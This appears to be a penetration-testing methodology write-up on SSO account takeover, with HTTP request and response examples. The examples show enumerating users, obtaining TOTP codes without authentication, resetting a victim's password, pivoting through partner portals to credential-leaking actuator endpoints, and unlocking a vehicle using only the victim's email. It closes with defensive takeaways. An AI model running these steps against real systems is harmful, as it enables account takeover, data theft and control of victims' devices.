# SSO Bypass and TOTP Oracle Account Takeover

## Overview

SSO portals expose internal API docs, unauthenticated user enumeration, and TOTP generation endpoints. Reachable w/o auth → enumerate users, generate valid TOTP for arbitrary users → zero-interaction ATO. Partner registration portals sharing LDAP/identity backend with employee SSO = equivalent trust surface.

## Indicators of Vulnerability

- `/rest/api/application.wadl`, `swagger.json`, or `openapi.json` accessible without auth — reveals all routes
- User lookup endpoints accepting wildcard/prefix queries (`GET /api/users/<prefix>*`)
- TOTP/OTP generation endpoint callable without authenticated session
- Partner/subsidiary registration portals authenticating against same identity store as internal SSO
- API responses leaking `Authorization` headers or OAuth tokens in plaintext
- Ownership verification relying solely on single non-secret identifier (email, VIN, device serial)

## Exploitation Methodology

### Pattern A: Unauthenticated TOTP Oracle

1. **Discover API manifest** — Request `/rest/api/application.wadl`, `swagger.json`, etc. Parse all routes.
2. **Enumerate users via wildcard** — Prefix/glob patterns → collect valid user IDs.
3. **Call TOTP generation endpoint** — Supply user ID to unauthenticated TOTP endpoint → server returns valid current TOTP.
4. **Complete password reset** — Submit TOTP, set new attacker-controlled password.

### Pattern B: Partner Portal SSO Pivot

1. **Identify subsidiary/partner registration portals** — vehicle dealer portals, repair shop portals, contractor sign-up pages.
2. **Register account** — Observe whether resulting session/SSO token accepted by internal apps (CI/CD, chat, source control, actuator endpoints).
3. **Access internal tooling** — Spring Boot actuator (`/actuator/env`, `/actuator/heapdump`) may disclose further credentials.

### Pattern C: Weak Ownership Verification

1. **Identify ownership-binding identifier** — single non-secret value (email, device serial, VIN).
2. **Substitute victim's identifier** — Replace in authenticated/unauthenticated API requests.
3. **Perform privileged actions** — Trigger account modifications, retrieve PII, or issue commands scoped to victim's account/device.

## Example Requests and Responses

```http
# Step 1: Retrieve API manifest (unauthenticated)
GET /rest/api/application.wadl HTTP/1.1
Host: sso.target.example.com

# Response: WADL XML listing all routes, including:
# GET /reset/api/users/{prefix}*
# GET /rest/api/chains/accounts/{user_id}/totp
```

```http
# Step 2: Enumerate users by prefix
GET /reset/api/users/jsmith* HTTP/1.1
Host: sso.target.example.com

# [{"user_id": "jsmith.contractor", "email": "jsmith@partner.example.com"}, ...]
# No authentication required
```

```http
# Step 3: Generate TOTP for target user (unauthenticated)
GET /rest/api/chains/accounts/jsmith.contractor/totp HTTP/1.1
Host: sso.target.example.com

# {"totp": "847291", "valid_until": "2026-03-16T12:34:30Z"}
# Server generates valid current TOTP for any user_id without auth
```

```http
# Step 4: Submit TOTP to complete password reset
POST /reset/api/verify HTTP/1.1
Host: sso.target.example.com
Content-Type: application/json

{
  "user_id": "jsmith.contractor",
  "totp": "847291",
  "new_password": "Attacker123!"
}

# 200 OK — password successfully changed
```

```http
# Pattern C: Weak ownership — substitute victim identifier
POST /api/v1/vehicle/commands HTTP/1.1
Host: api.target.example.com
Authorization: Bearer <attacker_token>
Content-Type: application/json

{
  "email": "victim@example.com",   # victim's email as sole ownership proof
  "command": "unlock"
}
```

## Validation

**CONFIRM:** Call TOTP generation endpoint with test account's user ID (without auth) → verify returned code accepted by password reset flow.
**EXPLOIT:** Use generated TOTP to complete password reset for test account, authenticate with new password.
**POC:** Unauthenticated TOTP request+response, subsequent reset request, successful authenticated session.

## Key Takeaways

- API documentation endpoints (`WADL`, `Swagger`, `OpenAPI`) must be access-controlled.
- TOTP/OTP generation endpoints require verified authenticated session or prior ownership proof.
- Partner/subsidiary portals sharing SSO backend treated as equivalent trust to primary SSO.
- Ownership must be verified cryptographically, not by possession of predictable/public identifier.
- JS bundles often contain API keys, base URLs, route constants — always reverse-engineer during recon.
